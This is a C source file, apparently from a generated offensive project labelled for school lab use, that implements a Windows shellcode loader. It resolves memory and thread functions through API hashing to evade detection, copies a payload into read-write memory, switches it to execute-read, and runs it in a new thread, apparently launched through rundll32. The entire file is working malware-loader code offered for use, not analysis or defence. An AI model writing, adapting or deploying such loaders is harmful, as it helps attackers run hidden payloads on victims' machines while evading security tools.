/*
 * flip.c - technique: VirtualAlloc RW -> copy -> VirtualProtect to
 * PAGE_EXECUTE_READ -> thread. Generated project; authorized school
 * lab use ONLY.
 */
#include <windows.h>
#include "runtime.h"
#include "config.h"
#include "hashes.h"

#if DEBUG_OUT
/* debug-only wrapper: announces thread entry, calls the payload, announces
   its return - separates payload-thread death from loader-side death */
static DWORD WINAPI wf_dbg_start(LPVOID p) {
    MessageBoxA(NULL, "payload thread entered", "wf-thr", 0);
    ((void (WINAPI*)(void))p)();
    MessageBoxA(NULL, "payload shellcode returned", "wf-thr", 0);
    return 0;
}
#endif

BOOL wf_exec(const BYTE* buf, DWORD len, void** rxBase, DWORD* rxLen) {
    typedef void* (WINAPI* fn_va_t)(void*, DWORD, DWORD, DWORD);
    typedef BOOL (WINAPI* fn_vp_t)(void*, DWORD, DWORD, DWORD*);
    typedef HANDLE (WINAPI* fn_ct_t)(void*, DWORD, void* (*)(void*), void*, DWORD, DWORD*);
    fn_va_t va;
    fn_vp_t vp;
    fn_ct_t ct;
    void* rx;
    DWORD oldprot = 0;

    *rxBase = NULL;
    *rxLen = 0;
    if (len == 0) return FALSE;

    va = (fn_va_t)wf_kfunc(HASH_VIRTUALALLOC);
    vp = (fn_vp_t)wf_kfunc(HASH_VIRTUALPROTECT);
    ct = (fn_ct_t)wf_kfunc(HASH_CREATETHREAD);
    if (va == NULL || vp == NULL || ct == NULL) return FALSE;

    rx = va(NULL, len, 0x3000 /* MEM_COMMIT|MEM_RESERVE */, 0x04 /* PAGE_READWRITE */);
    if (rx == NULL) return FALSE;

    wf_copy(rx, buf, (unsigned long)len);

    if (!vp(rx, len, PAGE_EXECUTE_READ, &oldprot)) return FALSE;

    *rxBase = rx;
    *rxLen = len;

    {
        typedef HANDLE (WINAPI* fn_wso_t)(void*, DWORD);
        fn_wso_t wso = (fn_wso_t)wf_kfunc(HASH_WAITFORSINGLEOBJECT);
        #if DEBUG_OUT
        HANDLE ht = ct(NULL, 0, (void* (*)(void*))wf_dbg_start, (void*)rx, 0, NULL);
#else
        HANDLE ht = ct(NULL, 0, (void* (*)(void*))rx, NULL, 0, NULL);
#endif
        if (ht == NULL) {
            return FALSE;
        }
        /* caller (rundll32 export) would exit and kill the payload thread */
        if (wso != NULL) wso(ht, 0xFFFFFFFF /* INFINITE */);
    }
    return TRUE;
}
